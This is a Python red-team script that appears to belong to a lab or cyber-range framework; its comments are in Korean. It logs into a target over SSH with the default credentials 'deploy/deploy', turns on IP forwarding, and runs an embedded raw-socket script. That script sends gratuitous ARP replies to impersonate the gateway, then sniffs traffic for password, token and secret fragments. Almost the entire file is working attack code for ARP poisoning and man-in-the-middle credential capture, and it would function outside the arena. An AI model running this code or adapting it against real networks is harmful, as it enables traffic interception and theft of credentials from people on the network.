"""Path N2 — ARP Spoofing MITM 공격.

ubuntu-arena 에서 gratuitous ARP 를 전송하여
게이트웨이(10.66.10.1) 를 사칭, arena-net 트래픽을 가로첈다.
"""

import os
import time

import paramiko

from lib.event_bus import publish

CAMPAIGN = os.environ.get("CAMPAIGN_ID", "unknown")
ROUND = int(os.environ.get("ROUND_NUM", "0"))
MODE = os.environ.get("ATTEMPT_MODE", "attack")
TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")

GATEWAY_IP = "10.66.10.1"
SPOOF_SECONDS = 12


def main() -> None:
    ctx = {"campaign": CAMPAIGN, "round": ROUND, "mode": MODE, "path": "N2"}
    publish("red.attempt.started", {**ctx, "target": TARGET, "technique": "arp_spoof"})

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        ssh.connect(TARGET, username="deploy", password="deploy", timeout=10)
    except Exception as e:
        print(f"[N2] SSH failed: {e}")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "ssh_failed"})
        return

    publish("red.foothold", {**ctx, "access": "ssh", "user": "deploy"})

    # 1. NIC 이름 + 자기 MAC 확인
    _, stdout, _ = ssh.exec_command(
        "ip -o link show | awk -F': ' '{print $2}' | grep -v lo | head -1"
    )
    nic = stdout.read().decode().strip()
    if not nic:
        print("[N2] No NIC found")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "no_nic"})
        ssh.close()
        return

    _, stdout, _ = ssh.exec_command(f"cat /sys/class/net/{nic}/address")
    my_mac = stdout.read().decode().strip()
    print(f"[N2] NIC: {nic}  MAC: {my_mac}")

    # 2. IP forwarding 확인
    _, stdout, _ = ssh.exec_command("cat /proc/sys/net/ipv4/ip_forward")
    fwd = stdout.read().decode().strip()
    if fwd != "1":
        print("[N2] IP forwarding disabled — trying to enable")
        _, _, stderr = ssh.exec_command("sudo sysctl -w net.ipv4.ip_forward=1 2>&1")
        err = stderr.read().decode().strip()
        if err and "denied" in err.lower():
            print(f"[N2] Cannot enable forwarding: {err}")
            publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "no_ip_forward"})
            ssh.close()
            return

    # 3. ARP spoof — gratuitous ARP 로 게이트웨이 사칭
    arp_spoof_script = f"""
import socket, struct, time, sys

def mac_bytes(mac_str):
    return bytes(int(b, 16) for b in mac_str.split(':'))

def build_garp(src_mac, src_ip, dst_ip):
    eth = b'\\xff\\xff\\xff\\xff\\xff\\xff' + src_mac + struct.pack('!H', 0x0806)
    arp = struct.pack('!HHBBH', 1, 0x0800, 6, 4, 2)  # ARP reply
    arp += src_mac + socket.inet_aton(src_ip)
    arp += b'\\xff\\xff\\xff\\xff\\xff\\xff' + socket.inet_aton(dst_ip)
    return eth + arp

try:
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    s.bind(('{nic}', 0))
except Exception as e:
    print(f'RAW_SOCKET_FAIL: {{e}}')
    sys.exit(1)

my_mac = mac_bytes('{my_mac}')
gw_ip = '{GATEWAY_IP}'
print(f'ARP_SPOOF_START: spoofing {{gw_ip}} as {{"{my_mac}"}}')

for _ in range({SPOOF_SECONDS * 2}):
    pkt = build_garp(my_mac, gw_ip, '10.66.10.255')
    s.send(pkt)
    time.sleep(0.5)

print('ARP_SPOOF_DONE')

# 패킷 캐처 (5초)
s2 = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(3))
s2.settimeout(5)
pkts = []
start = time.time()
while time.time() - start < 5:
    try:
        d = s2.recvfrom(65535)[0]
        pkts.append(d)
    except:
        break

creds = []
for p in pkts:
    try:
        payload = p[54:].decode('utf-8', 'ignore')
        low = payload.lower()
        if any(k in low for k in ['password', 'token', 'auth', 'secret', 'key']):
            creds.append(payload[:200])
    except:
        pass

print(f'CAPTURED: {{len(pkts)}} packets, {{len(creds)}} cred fragments')
for c in creds[:5]:
    print(f'CRED_FOUND: {{c}}')

s.close()
s2.close()
"""

    print(f"[N2] Launching ARP spoof against {GATEWAY_IP} for {SPOOF_SECONDS}s...")
    _, stdout, stderr = ssh.exec_command(
        f"python3 -c {repr(arp_spoof_script)} 2>&1",
        timeout=SPOOF_SECONDS + 15,
    )
    output = stdout.read().decode()
    print(f"[N2] Output:\n{output}")

    if "RAW_SOCKET_FAIL" in output:
        print("[N2] Raw socket denied — BLOCKED")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "raw_socket_denied"})
        ssh.close()
        return

    if "ARP_SPOOF_START" not in output:
        print("[N2] ARP spoof did not start")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "arp_spoof_failed"})
        ssh.close()
        return

    # 4. 결과 분석
    cred_lines = [l for l in output.split("\n") if l.startswith("CRED_FOUND:")]
    captured_line = [l for l in output.split("\n") if l.startswith("CAPTURED:")]

    print(f"[N2] Credential fragments found: {len(cred_lines)}")

    # 5. ARP 테이블 복원 시도
    ssh.exec_command("sudo arp -d " + GATEWAY_IP + " 2>/dev/null")
    ssh.exec_command("sudo sysctl -w net.ipv4.ip_forward=0 2>/dev/null")
    ssh.close()

    if cred_lines:
        publish("red.objective", {
            **ctx,
            "objective": "credentials_intercepted",
            "findings": len(cred_lines),
            "technique": "arp_spoof_mitm",
        })
        publish("red.done", {**ctx, "verdict": "BREACH",
                             "detail": f"ARP spoof MITM captured {len(cred_lines)} credential fragments"})
    elif "ARP_SPOOF_DONE" in output:
        publish("red.objective", {
            **ctx,
            "objective": "arp_cache_poisoned",
            "technique": "arp_spoof_mitm",
        })
        publish("red.done", {**ctx, "verdict": "BREACH+DETECTED",
                             "detail": "ARP spoof succeeded but no creds intercepted"})
    else:
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "arp_spoof_incomplete"})


if __name__ == "__main__":
    main()
